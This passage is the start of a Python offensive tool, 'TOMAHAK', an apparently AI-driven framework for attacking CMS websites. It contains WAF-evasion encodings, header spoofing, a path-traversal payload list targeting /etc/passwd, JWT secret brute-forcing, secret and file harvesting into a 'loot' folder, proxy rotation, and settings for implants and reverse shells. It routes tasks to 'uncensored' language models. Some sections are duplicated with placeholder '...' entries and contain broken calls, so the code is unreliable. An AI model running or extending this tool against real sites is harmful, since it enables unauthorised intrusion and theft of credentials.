#!/usr/bin/env python3
# tomahak.py - TOMAHAK v2.0
# AI-assisted CMS attack-surface framework: chaining, implant, template engine, agent memory.
# Authorised testing only.
from __future__ import annotations

import argparse
import base64
import binascii
import datetime
import hashlib
import hmac
import html
import json
import os
import random
import re
import secrets
import shlex
import signal
import socket
import string
import subprocess
import sys
import tempfile
import time
import urllib.parse
import zipfile
from dataclasses import dataclass, field, asdict
from pathlib import Path
from typing import Any, Callable, Iterable, Optional

try:
    import requests
    from requests.packages.urllib3.exceptions import InsecureRequestWarning
    requests.packages.urllib3.disable_warnings(InsecureRequestWarning)
except ImportError:
    sys.exit("missing dependency:  pip install requests")

VERSION = "2.0.0"
TOOL = "TOMAHAK"
MARK_PREFIX = "tmhk"

VENICE = "https://api.venice.ai/api/v1/chat/completions"
MODELS = ["venice-uncensored", "zai-org-glm-4.6", "qwen3-235b-a22b-instruct-2507", "llama-3.3-70b"]
DEFAULT_REPO = "https://raw.githubusercontent.com/persephrak/tomahak-templates/main"
HOME = Path(os.environ.get("TOMAHAK_HOME", Path.home() / ".tomahak"))
TPL_DIR = HOME / "templates"

# ---------------------------------------------------------------- palette

class C:
    ON = True
    D = "\033[2m"; B = "\033[1m"; R = "\033[0m"
    RED = "\033[91m"; GRN = "\033[92m"; YEL = "\033[93m"
    BLU = "\033[94m"; MAG = "\033[95m"; CYN = "\033[96m"; WHT = "\033[97m"


def col(s: str, *codes: str) -> str:
    return "".join(codes) + s + C.R if C.ON else s


def ts() -> str:
    return datetime.datetime.now().strftime("%H:%M:%S")


def rnd(n: int = 6) -> str:
    return "".join(random.choices(string.hexdigits.lower()[:16], k=n))


def slug(s: str) -> str:
    return re.sub(r"[^a-z0-9._-]+", "-", s.lower()).strip("-")[:80]


def now() -> str:
    return datetime.datetime.now().isoformat(timespec="seconds")


# ---------------------------------------------------------------- logging

class Log:
    def __init__(self, quiet: bool = False):
        self.quiet = quiet
        self.errs: list[str] = []

    def _p(self, tag: str, msg: str, c: str) -> None:
        if not self.quiet:
            print(f"{col(ts(), C.D)} {col(tag, c)} {msg}", flush=True)

    def phase(self, s: str) -> None:
        if not self.quiet:
            print(f"\n{col('▌', C.MAG, C.B)} {col(s.upper(), C.B)}", flush=True)

    def info(self, s: str) -> None: self._p("[*]", s, C.CYN)
    def ok(self, s: str) -> None: self._p("[+]", s, C.GRN)
    def hit(self, s: str) -> None: self._p("[!]", s, C.YEL)
    def crit(self, s: str) -> None: self._p("[X]", s, C.RED)
    def dbg(self, s: str) -> None: self._p("[-]", s, C.D)

    def err(self, s: str) -> None:
        self.errs.append(f"{now()} {s}")
        if not self.quiet:
            print(f"{col(ts(), C.D)} {col('[E]', C.RED)} {s}", file=sys.stderr, flush=True)


LOG = Log()

# ---------------------------------------------------------------- rate gate

class Gate:
    def __init__(self, per_min: float = 2.0):
        self.iv = 0.0 if per_min <= 0 else 60.0 / per_min
        self.last = 0.0
        self.n = 0

    def wait(self) -> None:
        if self.iv <= 0:
            self.n += 1
            return
        delta = time.time() - self.last
        if delta < self.iv:
            left = self.iv - delta
            if sys.stdout.isatty():
                while left > 0:
                    print(f"\r{col('  ⏳ next request in', C.D)} {left:5.1f}s ", end="", flush=True)
                    time.sleep(min(0.2, left)); left -= 0.2
                print("\r" + " " * 32 + "\r", end="", flush=True)
            else:
                time.sleep(left)
        self.last = time.time()
        self.n += 1


# ---------------------------------------------------------------- config

@dataclass
class Cfg:
    url: str = ""
    cookie: str = ""
    auth: str = ""
    headers: list[tuple[str, str]] = field(default_factory=list)
    proxies: list[str] = field(default_factory=list)
    no_proxy: bool = False
    burp: bool = False
    pause: bool = False
    verify: bool = True
    ca: Optional[str] = None
    timeout: float = 20.0
    rate: float = 2.0
    max_payloads: int = 25
    out: Path = Path(".")
    key: str = ""
    model: str = MODELS[0]
    no_ai: bool = False
    yes: bool = False
    quiet: bool = False
    session: str = ""
    agent_file: Optional[Path] = None
    no_agent: bool = False
    shell: Optional[Path] = None
    implant: bool = False
    connect: str = ""
    interactive: bool = False
    onexec: str = ""
    lhost: str = ""
    lport: int = 0
    pwn: bool = False
    templates: bool = True
    template_severity: str = "low"
    update: bool = False
    repo: str = DEFAULT_REPO
    proxy_chain: bool = False
    chain_all: bool = False
    only: list[str] = field(default_factory=list)
    skip: list[str] = field(default_factory=list)
    dump_dir: Optional[Path] = None


# ---------------------------------------------------------------- http

class Blocked(Exception):
    pass


class Http:
    """Session with proxy chaining, Burp integration and WAF awareness."""

    def __init__(self, cfg: Cfg, gate: Gate):
        self.cfg = cfg
        self.gate = gate
        self.s = requests.Session()
        self.s.max_redirects = 5
        self.s.verify = cfg.verify
        if cfg.ca:
            self.s.verify = cfg.ca
        self.proxies = list(cfg.proxies)
        if cfg.burp and not self.no_proxy_hit("127.0.0.1:8080"):
            self.proxies.insert(0, "http://127.0.0.1:8080")
        self.pidx = 0
        self.history: list[dict] = []
        self.waf: Optional[str] = None
        self.ua_pool = [
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0 Safari/537.36",
            "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.4 Safari/605.1.15",
            "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:128.0) Gecko/20100101 Firefox/128.0",
        ]
        self.ua = random.choice(self.ua_pool)

    def no_proxy_hit(self, needle: str) -> bool:
        return any(needle in p for p in self.proxies)

    def _proxy(self) -> Optional[dict]:
        if self.cfg.no_proxy or not self.proxies:
            return None
        p = self.proxies[self.pidx % len(self.proxies)]
        return {"http": p, "https": p}

    def _advance(self) -> bool:
        if not self.cfg.proxy_chain or len(self.proxies) < 2:
            return False
        self.pidx = (self.pidx + 1) % len(self.proxies)
        LOG.hit(f"proxy chain -> {self.proxies[self.pidx]}")
        return True

    def _headers(self, extra: Optional[dict]) -> dict:
        h = {
            "User-Agent": self.ua if random.random() < 0.5 else random.choice(self.ua_pool),
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "Accept-Encoding": "gzip, deflate",
            "Upgrade-Insecure-Requests": "1",
            "Sec-Fetch-Site": "none", "Sec-Fetch-Mode": "navigate", "Sec-Fetch-User": "?1",
            "Cache-Control": "max-age=0",
            "Connection": "close",
        }
        if self.cfg.cookie:
            h["Cookie"] = self.cfg.cookie
        if self.cfg.auth:
            h["Authorization"] = self.cfg.auth
        for k, v in self.cfg.headers:
            h[k] = v
        if self.cfg.burp:
            h["X-Tomahak"] = MARK
        if extra:
            h.update(extra)
        return h

    def go(self, method: str, url: str, data: Any = None, files: Any = None,
           headers: Optional[dict] = None, allow_redirects: bool = True,
           timeout: Optional[float] = None) -> requests.Response:
        self.gate.wait()
        if self.cfg.pause and sys.stdout.isatty():
            print(col(f"  ⏸  {method} {url[:110]}", C.D), end="", flush=True)
            input("  ↵ ")
        kw = dict(headers=self._headers(headers), data=data, files=files,
                  allow_redirects=allow_redirects, timeout=timeout or self.cfg.timeout,
                  proxies=self._proxy(), verify=self.s.verify)
        t0 = time.time()
        try:
            r = self.s.request(method, url, **kw)
        except requests.exceptions.SSLError:
            if self.s.verify is True:
                LOG.dbg("TLS failure, retrying unverified")
                self.s.verify = False
                r = self.s.request(method, url, **kw, verify=False)
            else:
                raise
        except (requests.exceptions.ProxyError, requests.exceptions.ConnectionError) as e:
            if self._advance():
                return self.go(method, url, data, files, headers, allow_redirects, timeout)
            raise
        dt = time.time() - t0
        blob = (r.text or "")[:20000] + " " + json.dumps(dict(r.headers))
        for name, sig in WAF_SIGS:
            if re.search(sig, blob, re.I):
                if self.waf != name:
                    self.waf = name
                    LOG.hit(f"WAF: {name}")
        self.history.append({"t": now(), "m": method, "u": url, "s": r.status_code,
                             "len": len(r.content or b""), "dt": round(dt, 2)})
        return r

    def get(self, url: str, **kw) -> requests.Response:
        return self.go("GET", url, **kw)

    def post(self, url: str, data=None, **kw) -> requests.Response:
        if data and not isinstance(data, (bytes, dict)) and "Content-Type" not in (kw.get("headers") or {}):
            kw.setdefault("headers", {})["Content-Type"] = "application/x-www-form-urlencoded"
        return self.go("POST", url, data=data, **kw)


MARK = rnd(10)

WAF_SIGS = [
    ("Cloudflare", r"cloudflare|cf-ray|__cfduid"),
    ("Sucuri", r"sucuri|cloudproxy"),
    ("AWS WAF", r"awselb|aws-waf|request blocked"),
    ("Akamai", r"akamai|ak-bmsc"),
    ("Imperva", r"incapsula|imperva|x-iinfo"),
    ("F5 BIG-IP", r"big-ip|ts\d{4,}"),
    ("ModSecurity", r"mod_security|modsecurity|not acceptable"),
    ("Wordfence", r"wordfence"),
    ("Barracuda", r"barra_counter_session|barracuda"),
    ("Fastly", r"fastly|x-served-by"),
]

# ---------------------------------------------------------------- agent memory

class Agent:
    """Persistent per-target brain. Learns bypasses, creds, endpoints; survives runs."""

    def __init__(self, cfg: Cfg):
        self.cfg = cfg
        self.data: dict = {}
        self.path: Optional[Path] = None
        if cfg.no_agent:
            return
        self.path = cfg.agent_file or (HOME / "agents" / f"{hashlib.sha1(cfg.url.encode()).hexdigest()[:16]}.json")
        self.path.parent.mkdir(parents=True, exist_ok=True)
        if self.path.exists():
            try:
                self.data = json.loads(self.path.read_text())
                LOG.dbg(f"agent loaded: run #{self.data.get('runs', 0) + 1}")
            except Exception as e:
                LOG.err(f"agent unreadable: {e}")
                self.data = {}
        if not self.data:
            self.data = {"target": cfg.url, "created": now(), "runs": 0, "stack": {},
                         "bypass": {}, "creds": [], "endpoints": [], "shell": {},
                         "templates_version": "", "confirmed": [], "dead": []}
        self.data["runs"] = self.data.get("runs", 0) + 1
        self.data["last"] = now()

    # -- stack
    def stack(self) -> dict: return self.data.setdefault("stack", {})
    def set_stack(self, k: str, v: Any) -> None: self.stack()[k] = v

    # -- bypass memory
    def good(self, kind: str) -> list[str]: return self.data.setdefault("bypass", {}).setdefault(kind, [])
    def learn(self, kind: str, label: str) -> None:
        g = self.good(kind)
        if label not in g:
            g.append(label); LOG.dbg(f"learned {kind}:{label}")

    # -- creds
    def add_cred(self, user: str, pw: str, source: str = "") -> None:
        for c in self.data["creds"]:
            if c["u"] == user and c["p"] == pw:
                return
        self.data["creds"].append({"u": user, "p": pw, "src": source})
        LOG.ok(f"credential stored: {user}")

    def creds(self) -> list[dict]: return self.data.get("creds", [])

    # -- endpoints
    def endpoint(self, url: str) -> None:
        if url not in self.data["endpoints"]:
            self.data["endpoints"].append(url)

    def endpoints(self) -> list[str]: return self.data.get("endpoints", [])

    # -- shell
    def shell(self) -> dict: return self.data.setdefault("shell", {})
    def set_shell(self, url: str, token: str) -> None:
        self.data["shell"] = {"url": url, "token": token, "since": now()}

    # -- templates
    def tpl_stale(self) -> bool:
        return self.data.get("templates_version", "") != self.version

    version = ""

    # -- confirmed
    def confirm(self, key: str, ev: Any = None) -> None:
        if key not in [c["k"] for c in self.data["confirmed"]]:
            self.data["confirmed"].append({"k": key, "ev": ev, "t": now()})

    def confirmed(self) -> list[dict]: return self.data.get("confirmed", [])

    def save(self) -> None:
        if not self.path:
            return
        try:
            self.path.write_text(json.dumps(self.data, indent=1))
        except Exception as e:
            LOG.err(f"agent save failed: {e}")

    def reset_bypass(self) -> None:
        self.data["bypass"] = {}
        self.data["dead"] = []
        LOG.info("bypass memory reset (templates changed)")


# ---------------------------------------------------------------- session store

class Store:
    """Persisted findings + extracted artefacts for a named engagement."""

    def __init__(self, cfg: Cfg):
        self.dir = cfg.out
        self.dir.mkdir(parents=True, exist_ok=True)
        if cfg.dump_dir:
            cfg.dump_dir.mkdir(parents=True, exist_ok=True)
        self.dump = cfg.dump_dir or (self.dir / "loot")
        self.dump.mkdir(parents=True, exist_ok=True)
        self.findings: list[dict] = []
        self.dumps: list[dict] = []
        self.audit: list[dict] = []
        self.proofs: list[dict] = []

    def add(self, kind: str, sev: str, title: str, url: str = "", ev: Any = None) -> dict:
        f = {"kind": kind, "sev": sev, "title": title, "url": url, "ev": ev, "t": now()}
        self.findings.append(f)
        (LOG.crit if sev == "P1" else LOG.hit if sev == "P2" else LOG.ok)(f"[{sev}] {title}")
        return f

    def proof(self, cls: str, url: str, payload: str, ev: Any, bypass: str = "") -> dict:
        p = {"cls": cls, "url": url, "payload": payload, "ev": ev, "bypass": bypass, "t": now()}
        self.proofs.append(p)
        return p

    def save(self, name: str, data: bytes | str) -> Path:
        p = self.dump / slug(name)
        p.write_bytes(data.encode() if isinstance(data, str) else data)
        return p


# ---------------------------------------------------------------- bypass engine

SQL_KW = ["UNION", "SELECT", "FROM", "WHERE", "AND", "OR", "ORDER", "BY", "NULL",
          "CONCAT", "GROUP", "LIMIT", "SLEEP", "BENCHMARK", "INFORMATION_SCHEMA"]

TRAVERSAL = [
    "../../../../etc/passwd",
    "..%2f..%2f..%2f..%2fetc/passwd",
    "%2e%2e%2f" * 4 + "etc/passwd",
    "....//" * 4 + "etc/passwd",
    "..;/" * 4 + "etc/passwd",
    "..%252f" * 4 + "etc/passwd",
    "%c0%ae%c0%ae%c0%af" * 4 + "etc/passwd",
    "..%5c..%5c..%5c..%5cetc/passwd",
    "....\\/" * 4 + "etc/passwd",
    "/etc/passwd%00",
    "/etc/passwd%00.png",
    "%2fetc%2fpasswd",
]


def hexify(s: str, style: str = "x") -> str:
    if style == "x":
        return "".join(f"\\x{ord(c):02x}" for c in s)
    if style == "0x":
        return "0x" + s.encode().hex()
    if style == "u":
        return "".join(f"%u00{ord(c):02x}" for c in s)
    if style == "ent":
        return "".join(f"&#{ord(c)};" for c in s)
    if style == "entx":
        return "".join(f"&#x{ord(c):x};" for c in s)
    return s


def pct(s: str, depth: int = 1) -> str:
    for _ in range(depth):
        s = "".join(f"%{ord(c):02x}" if not c.isalnum() else c for c in s)
    return s


def split_kw(s: str, sep: str = "/**/") -> str:
    for kw in SQL_KW:
        s = re.sub(rf"\b{kw}\b", sep.join(kw), s, flags=re.I)
    return s


def spaces(s: str, sp: str) -> str:
    return re.sub(r"\s+", sp, s)


def flipcase(s: str) -> str:
    return "".join(c.upper() if i % 2 else c.lower() for i, c in enumerate(s))


def variants(payload: str, cls: str = "generic") -> list[tuple[str, str]]:
    """(label, payload) pairs, safest first, ordered by agent memory."""
    out: list[tuple[str, str]] = [("raw", payload)]

    if cls == "lfi":
        for t in TRAVERSAL:
            out.append((f"trav:{t[:14]}", t))
    else:
        out += [
            ("url1", pct(payload, 1)),
            ("url2", pct(payload, 2)),
            ("url3", pct(payload, 3)),
            ("hex", hexify(payload, "x")),
            ("0x", hexify(payload, "0x")),
            ("uni", hexify(payload, "u")),
            ("ent", hexify(payload, "ent")),
            ("entx", hexify(payload, "entx")),
            ("case", flipcase(payload)),
            ("comment", split_kw(payload)),
            ("tab", spaces(payload, "%09")),
            ("vt", spaces(payload, "%0b")),
            ("ff", spaces(payload, "%0c")),
            ("plus", spaces(payload, "+")),
            ("nbsp", spaces(payload, "%a0")),
            ("null", payload + "%00"),
            ("nlpre", "%0a" + payload),
            ("crpre", "%0d%0a" + payload),
            ("semi", payload.replace(" ", "%20;")),
            ("backtick", split_kw(payload, "`")),
        ]
        if cls == "sqli":
            out += [
                ("cmt-dash", payload.replace("-- -", "#")),
                ("cmt-hash", payload.replace("-- -", "--+")),
                ("cmt-c", payload.replace("-- -", "/**/")),
                ("cmt-pct", payload.replace("-- -", "%23")),
            ]
    # HPP duplicate
    out.append(("hpp", payload + "&" + payload))
    return out


WAF_HEADER_SETS: list[tuple[str, dict]] = [
    ("none", {}),
    ("xff", {"X-Forwarded-For": "127.0.0.1", "X-Real-IP": "127.0.0.1"}),
    ("xff-pub", {"X-Forwarded-For": f"{random.randint(1,223)}.{random.randint(0,255)}.{random.randint(0,255)}.{random.randint(1,254)}",
                 "X-Originating-IP": "127.0.0.1", "X-Remote-IP": "127.0.0.1", "X-Remote-Addr": "127.0.0.1"}),
    ("orig-url", {"X-Original-URL": "/", "X-Rewrite-URL": "/"}),
    ("host", {"X-Forwarded-Host": "localhost", "X-Host": "localhost"}),
    ("method", {"X-HTTP-Method-Override": "GET"}),
    ("cl", {"Content-Type": "application/x-www-form-urlencoded", "Transfer-Encoding": "chunked"}),
    ("br", {"Accept-Encoding": "gzip, deflate, br, zstd"}),
]

WAF_STATUS = {403, 406, 429, 501, 503}


def blocked(r: requests.Response) -> bool:
    if r.status_code in WAF_STATUS:
        return True
    head = (r.text or "")[:4000].lower()
    return any(s in head for s in ("not acceptable", "request blocked", "access denied",
                                   "captcha", "cf-error", "incapsula", "attention required"))


SQL_ERR = [
    r"SQL syntax.*MySQL", r"Warning.*mysql_", r"valid MySQL result", r"MySqlClient\.",
    r"PostgreSQL.*ERROR", r"Warning.*\Wpg_", r"valid PostgreSQL result", r"Npgsql\.",
    r"Driver.* SQL[\-\_\ ]*Server", r"OLE DB.* SQL Server", r"SQLServer JDBC Driver",
    r"Microsoft SQL Native Client", r"ODBC SQL Server Driver", r"SQLite/JDBCDriver",
    r"SQLite\.Exception", r"System\.Data\.SQLite\.SQLiteException", r"Oracle error",
    r"Oracle.*Driver", r"quoted string not properly terminated", r"unclosed quotation mark",
    r"SQLSTATE\[", r"PDOException", r"mysqli_sql_exception", r"pg_query\(\)",
]
SQL_RE = re.compile("|".join(SQL_ERR), re.I)


# ---------------------------------------------------------------- venice

class Venice:
    def __init__(self, cfg: Cfg):
        self.cfg = cfg
        self.key = cfg.key
        self.chain = [cfg.model] + [m for m in MODELS if m != cfg.model]
        self.model = cfg.model
        self.calls = 0

    def chat(self, system: str, user: str, temp: float = 0.25, max_tokens: int = 2600) -> str:
        if self.cfg.no_ai or not self.key:
            return ""
        for _ in range(4):
            if not self.chain:
                return ""
            body = {
                "model": self.model,
                "messages": [{"role": "system", "content": system}, {"role": "user", "content": user}],
                "temperature": temp, "max_tokens": max_tokens,
                "venice_parameters": {"include_venice_system_prompt": False},
            }
            try:
                self.calls += 1
                r = requests.post(VENICE, json=body, timeout=180,
                                  headers={"Authorization": f"Bearer {self.key}",
                                           "Content-Type": "application/json"})
                if r.status_code == 429:
                    time.sleep(20); continue
                if r.status_code in (400, 404, 422):
                    self.chain.pop(0)
                    if self.chain:
                        self.model = self.chain[0]
                        LOG.hit(f"model rejected, trying {self.model}")
                    continue
                if r.status_code >= 500:
                    time.sleep(6); continue
                r.raise_for_status()
                return (r.json().get("choices") or [{}])[0].get("message", {}).get("content", "") or ""
            except Exception as e:
                LOG.err(f"venice: {e}"); time.sleep(4)
        return ""

    def json_call(self, system: str, user: str, temp: float = 0.25, max_tokens: int = 3200) -> Any:
        raw = self.chat(system + "\nReply with ONLY valid JSON, no prose, no fences.",
                        user, temp, max_tokens)
        return extract_json(raw)


def extract_json(raw: str) -> Any:
    if not raw:
        return None
    s = re.sub(r"^```(?:json)?|```$", "", raw.strip(), flags=re.M).strip()
    for i, ch in enumerate(s):
        if ch in "{[":
            for j in range(len(s), i, -1):
                if s[j - 1] in "}]":
                    try:
                        return json.loads(s[i:j])
                    except Exception:
                        continue
            break
    return None
   
 # ---------------------------------------------------------------- fingerprint data

PROBE = [...]

CMS = {
  "WordPress": (2, [r"/wp-content/", r"/wp-includes/", r'name="generator" content="WordPress', r"wp-json"]),
  ...
}

# ---------------------------------------------------------------- fingerprint data

PROBE = [
    "/robots.txt", "/sitemap.xml", "/favicon.ico", "/crossdomain.xml", "/.well-known/security.txt",
    "/readme.html", "/license.txt", "/wp-login.php", "/wp-json/wp/v2/users", "/wp-json/",
    "/?rest_route=/", "/wp-content/", "/wp-includes/", "/xmlrpc.php", "/wp-admin/",
    "/administrator/", "/administrator/manifests/files/joomla.xml", "/language/en-GB/en-GB.xml",
    "/configuration.php-dist", "/CHANGELOG.txt", "/core/COPYRIGHT.txt", "/user/login",
    "/user/register", "/umbraco/", "/trace.axd", "/Global.asax", "/web.config", "/elmah.axd",
    "/magento_version", "/admin", "/graphql", "/api", "/swagger.json", "/openapi.json",
    "/phpinfo.php", "/info.php", "/server-status", "/.env", "/.git/HEAD", "/composer.json",
    "/package.json", "/backup.zip", "/db.sql", "/.DS_Store",
]

CMS: dict[str, tuple[int, list[str]]] = {
    "WordPress": (5, [r"/wp-content/", r"/wp-includes/", r'content="WordPress', r"wp-json", r"wp-block-"]),
    "Joomla": (4, [r"/components/com_", r'content="Joomla', r"/media/system/js/", r"joomla"]),
    "Drupal": (4, [r'content="Drupal', r"/sites/default/files/", r"Drupal\.settings", r"drupal"]),
    "Magento": (4, [r"/skin/frontend/", r"Magento", r"mage/cookies", r"/static/version"]),
    "PrestaShop": (4, [r"prestashop", r"/modules/ps_", r"var prestashop"]),
    "Ghost": (4, [r'content="Ghost', r"/ghost/", r"ghost-url"]),
    "TYPO3": (4, [r"typo3", r"/typo3temp/", r"/typo3conf/"]),
    "Concrete5": (3, [r"concrete5", r"/concrete/js/"]),
    "OpenCart": (3, [r"opencart", r"catalog/view/theme"]),
    "Django": (3, [r"csrfmiddlewaretoken", r"__admin_media_prefix__"]),
    "Rails": (3, [r'content="authenticity_token', r"rails"]),
    "Laravel": (3, [r"laravel_session", r"XSRF-TOKEN"]),
    "ASP.NET": (3, [r"__VIEWSTATE", r"X-AspNet-Version", r"ASP\.NET"]),
    "Umbraco": (4, [r"umbraco", r"/umbraco/"]),
    "Sitecore": (3, [r"sitecore", r"/sitecore/"]),
    "Shopify": (3, [r"cdn\.shopify\.com", r"shopify"]),
    "Wix": (3, [r"wix\.com", r"parastorage"]),
}

SEC_HEADERS = ["strict-transport-security", "content-security-policy", "x-frame-options",
               "x-content-type-options", "referrer-policy", "permissions-policy",
               "cross-origin-opener-policy"]

SECRET_PAT = [
    ("AWS", r"AKIA[0-9A-Z]{16}"), ("AWS secret", r"(?i)aws.{0,20}['\"][0-9a-zA-Z/+]{40}['\"]"),
    ("Google API", r"AIza[0-9A-Za-z_\-]{35}"), ("Stripe", r"(?:sk|pk)_(?:live|test)_[0-9a-zA-Z]{16,}"),
    ("Slack", r"xox[baprs]-[0-9A-Za-z\-]{10,}"), ("GitHub", r"gh[pousr]_[0-9A-Za-z]{36,}"),
    ("JWT", r"eyJ[A-Za-z0-9_\-]{8,}\.eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}"),
    ("Private key", r"-----BEGIN (?:RSA |EC |OPENSSH )?PRIVATE KEY-----"),
    ("SendGrid", r"SG\.[0-9A-Za-z_\-]{22}\.[0-9A-Za-z_\-]{43}"),
    ("Mapbox", r"pk\.[0-9a-zA-Z]{60,}"),
    ("Discord hook", r"discord(?:app)?\.com/api/webhooks/\d+/[\w-]+"),
    ("Slack hook", r"hooks\.slack\.com/services/[A-Za-z0-9/]+"),
    ("Zapier hook", r"hooks\.zapier\.com/hooks/catch/[\w/]+"),
    ("Make hook", r"hook\.(?:eu\d\.)?make\.com/[\w]+"),
]

# ---------------------------------------------------------------- recon

class Recon:
    def __init__(self, cfg: Cfg, http: Http, st: Store, ag: Agent):
        self.cfg, self.http, self.st, self.ag = cfg, http, st, ag
        self.base = cfg.url
        self.root = requests.Response()
        self.title = ""
        self.server = ""
        self.assets: list[str] = []

    def baseline(self) -> None:
        LOG.phase("baseline")
        try:
            r = self.http.get(self.base)
        except Exception as e:
            LOG.err(f"unreachable: {e}")
            raise SystemExit(2)
        self.root = r
        LOG.info(f"{r.status_code} {len(r.content)}b {r.headers.get('Server','')}")
        m = re.search(r"<title[^>]*>(.*?)</title>", r.text or "", re.I | re.S)
        self.title = html.unescape(m.group(1).strip())[:120] if m else ""
        if self.title:
            LOG.info(f"title: {self.title}")
        if r.status_code in (401, 403):
            LOG.hit("login required")

    def fingerprint(self) -> None:
        LOG.phase("fingerprint")
        hay = (self.root.text or "")[:200000] + json.dumps(dict(self.root.headers)) + \
              " ".join(self.root.cookies.keys())
        self.server = self.root.headers.get("Server", "")
        for name, (w, sigs) in CMS.items():
            score = 0
            for s in sigs:
                if re.search(s, hay, re.I):
                    score += w
            gen = re.search(r'name="generator" content="([^"]+)"', hay, re.I)
            if gen and name.lower() in gen.group(1).lower():
                score += 6
            if score:
                self.ag.set_stack(name, score)
                LOG.ok(f"{name} score={score}")
        if not self.ag.stack():
            self.ag.set_stack("Unknown", 1)
        top = max(self.ag.stack().items(), key=lambda x: x[1])
        LOG.info(f"primary: {top[0]}")

    def harvest(self) -> None:
        LOG.phase("assets")
        body = self.root.text or ""
        pats = [r'<script[^>]+src=["\']([^"\']+)', r'<link[^>]+href=["\']([^"\']+\.css)',
                r'(/wp-content/(?:themes|plugins)/[^"\'\s>]+)', r'(/templates/[^"\'\s>]+)',
                r'(/[^"\'\s]+\.js(?:\?[^"\'\s]*)?)']
        seen = set()
        for p in pats:
            for m in re.finditer(p, body, re.I):
                u = urllib.parse.urljoin(self.base + "/", m.group(1))
                if u not in seen and len(seen) < 30:
                    seen.add(u); self.assets.append(u)
        LOG.info(f"{len(self.assets)} assets")
        for a in self.assets[:8]:
            self.scan_js(a)

    def scan_js(self, url: str) -> None:
        try:
            r = self.http.get(url)
        except Exception:
            return
        body = r.text or ""
        for name, pat in SECRET_PAT:
            for m in re.finditer(pat, body):
                v = m.group(0)
                if len(v) < 8:
                    continue
                self.st.add("secret", "P1", f"{name} in {Path(urllib.parse.urlparse(url).path).name}",
                            url, v[:120])
                self.ag.confirm(f"secret:{name}:{hashlib.md5(v.encode()).hexdigest()[:8]}")
                self.st.save(f"secret-{name}-{rnd(4)}.txt", v)
                break
        if "eyJ" in body:
            self.jwt_audit(body, url)

    def jwt_audit(self, blob: str, src: str) -> None:
        for m in set(re.findall(SECRET_PAT[6][1], blob)) or set():
            self.jwt_inspect(m, src)
        for c in self.cfg.cookie.split(";"):
            if "=" in c:
                v = c.split("=", 1)[1].strip()
                if v.startswith("eyJ"):
                    self.jwt_inspect(v, "cookie")

    def jwt_inspect(self, tok: str, src: str) -> None:
        parts = tok.split(".")
        if len(parts) != 3:
            return
        try:
            h = json.loads(base64.urlsafe_b64decode(parts[0] + "==="))
            b = json.loads(base64.urlsafe_b64decode(parts[1] + "==="))
        except Exception:
            return
        LOG.hit(f"JWT {h.get('alg')} from {src}")
        if str(h.get("alg", "")).lower() == "none":
            self.st.add("jwt", "P1", "alg=none accepted shape", src, json.dumps(h))
        if "exp" not in b:
            self.st.add("jwt", "P3", "JWT without exp", src, json.dumps(b)[:200])
        if str(h.get("alg", "")).upper().startswith("HS"):
            for pw in ["secret", "password", "changeme", "jwt", "key", "admin", "test",
                       "s3cr3t", "supersecret", "mysecret"]:
                sig = base64.urlsafe_b64encode(
                    hmac.new(pw.encode(), f"{parts[0]}.{parts[1]}".encode(),
                             getattr(hashlib, "sha" + str(h.get("alg", "HS256"))[2:].lower(),
                                     hashlib.sha256)).digest()).rstrip(b"=").decode()
                if hmac.compare_digest(sig, parts[2]):
                    self.st.add("jwt", "P1", f"JWT secret = {pw}", src, pw)
                    self.ag.add_cred("<jwt>", pw, "jwt")
                    break

    def probe(self) -> None:
        LOG.phase("probe")
        soft = self._soft404()
        for p in PROBE:
            url = self.base + p
            try:
                r = self.http.get(url)
            except Exception:
                continue
            if r.status_code not in (200, 401, 403, 500):
                continue
            if soft and r.status_code == 200 and self._like_soft(r):
                continue
            sev = "P1" if any(k in p for k in (".env", ".git/", "backup", "db.sql", "phpinfo", "server-status")) else "P3"
            self.st.add("expose", sev, f"{r.status_code} {p}", url, len(r.content))
            self.ag.endpoint(url)
            self.st.save(f"probe{r.replace('/','_')}.html", (r.text or "")[:200000])
            self.scan_js(url)

    def _soft404(self) -> bool:
        try:
            r = self.http.get(self.base + "/thk-" + rnd(12) + ".nope")
            return r.status_code == 200
        except Exception:
            return False

    def _like_soft(self, r: requests.Response) -> bool:
        a, b = len(r.content), len(self.root.content)
        if b == 0:
            return False
        return 0.85 < (a / b) < 1.15 and r.text[:500] == self.root.text[:500]

    def decide(self) -> None:
        LOG.phase("stack")
        stack = {k: v for k, v in self.ag.stack().items() if v >= 3}
        if not stack:
            LOG.hit("low confidence fingerprint")
        for k in stack:
            LOG.info(k)
        ver = re.findall(r"(?:ver=|version[=/])([\d.]+)", self.root.text or "", re.I)
        if ver:
            self.ag.set_stack("versions", sorted(set(ver))[:6])
            LOG.info(f"versions: {ver[:3]}")
        for c in self.root.cookies:
            flags = []
            if not c.secure: flags.append("no-Secure")
            if "httponly" not in str(getattr(c, "_rest", {})).lower(): flags.append("no-HttpOnly")
            if not c.has_nonstandard_attr("samesite"): flags.append("no-SameSite")
            if flags:
                self.st.add("cookie", "P3", f"cookie {c.name}: {', '.join(flags)}", self.base)


# ---------------------------------------------------------------- audit

class Audit:
    def __init__(self, cfg: Cfg, http: Http, st: Store):
        self.cfg, self.http, self.st = cfg, http, st

    def run(self) -> None:
        LOG.phase("audit")
        r = self.http.get(self.cfg.url)
        h = {k.lower(): v for k, v in r.headers.items()}
        missing = [x for x in SEC_HEADERS if x not in h]
        if missing:
            self.st.add("headers", "P3", "missing headers: " + ", ".join(missing), self.cfg.url)
        if "x-frame-options" not in h and "frame-ancestors" not in h.get("content-security-policy", ""):
            self.st.add("clickjack", "P3", "no frame protection", self.cfg.url)
        csp = h.get("content-security-policy", "")
        if "unsafe-inline" in csp:
            self.st.add("csp", "P3", "CSP allows unsafe-inline", self.cfg.url)
        if h.get("server"):
            self.st.add("banner", "P4", f"Server: {h['server']}", self.cfg.url)
        self._cors()
        self._trace()
        self._paths()
        self._graphql()
        self._xmlrpc()

    def _cors(self) -> None:
        for origin in ("https://thk.evil", "null"):
            try:
                r = self.http.get(self.cfg.url, headers={"Origin": origin})
